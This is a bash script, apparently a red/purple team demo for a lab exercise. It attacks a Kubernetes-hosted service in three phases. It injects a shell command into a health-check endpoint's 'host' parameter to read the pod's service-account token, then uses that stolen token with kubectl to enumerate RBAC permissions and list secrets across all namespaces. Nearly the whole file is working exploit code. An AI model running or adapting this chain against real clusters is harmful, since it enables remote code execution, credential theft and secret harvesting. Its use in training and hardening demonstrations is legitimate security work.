#!/usr/bin/env bash
# ==============================================================================
# Operation: Section-9-Override — Automated Red/Purple Team Demo Runner
# オペレーション：セクション9・オーバーライド — 自動レッド/パープルチーム演習スクリプト
# ==============================================================================

TARGET_IP="${1:-192.168.1.168}"
API_PORT="30888"
K3S_PORT="6443"

echo "=================================================================="
echo "🛡️  OPERATION: SECTION-9-OVERRIDE | Target: $TARGET_IP"
echo "🛡️  オペレーション：セクション9・オーバーライド | 標的: $TARGET_IP"
echo "=================================================================="

# Phase 1 & 2: Command Injection & ServiceAccount JWT Exfiltration
echo -e "\n[Phase 1-2] Exploiting /api/v1/health RCE & Extracting K8s JWT Token..."
echo "[フェーズ 1-2] /api/v1/health のRCEを悪用し、K8s JWTトークンを窃取中..."
SA_TOKEN=$(curl -sG "http://$TARGET_IP:$API_PORT/api/v1/health" \
  --data-urlencode "host=127.0.0.1; cat /var/run/secrets/kubernetes.io/serviceaccount/token" | jq -r .diagnostic_output | tail -n 1)

if [[ -z "$SA_TOKEN" || "$SA_TOKEN" == "null" ]]; then
  echo "❌ Failed to retrieve ServiceAccount token. Ensure target node is online."
  exit 1
fi
echo "✅ Captured JWT Token: ${SA_TOKEN:0:45}..."

# Phase 3: RBAC Enumeration & Secret Harvesting
echo -e "\n[Phase 3] Enumerating Kubernetes RBAC Permissions (Port $K3S_PORT)..."
echo "[フェーズ 3] Kubernetes RBAC権限の列挙を実行中..."
kubectl --server="https://$TARGET_IP:$K3S_PORT" --insecure-skip-tls-verify \
  --token="$SA_TOKEN" auth can-i --list

echo -e "\n[Phase 3] Attempting Secret Enumeration (Blocked if Phase 4 Hardening is Active)..."
echo "[フェーズ 3] シークレット列挙を試行中（フェーズ4堅牢化済みならブロックされます）..."
kubectl --server="https://$TARGET_IP:$K3S_PORT" --insecure-skip-tls-verify \
  --token="$SA_TOKEN" get secrets -A

echo -e "\n✅ Demo Execution Complete! / デモ実行完了！"
echo "=================================================================="
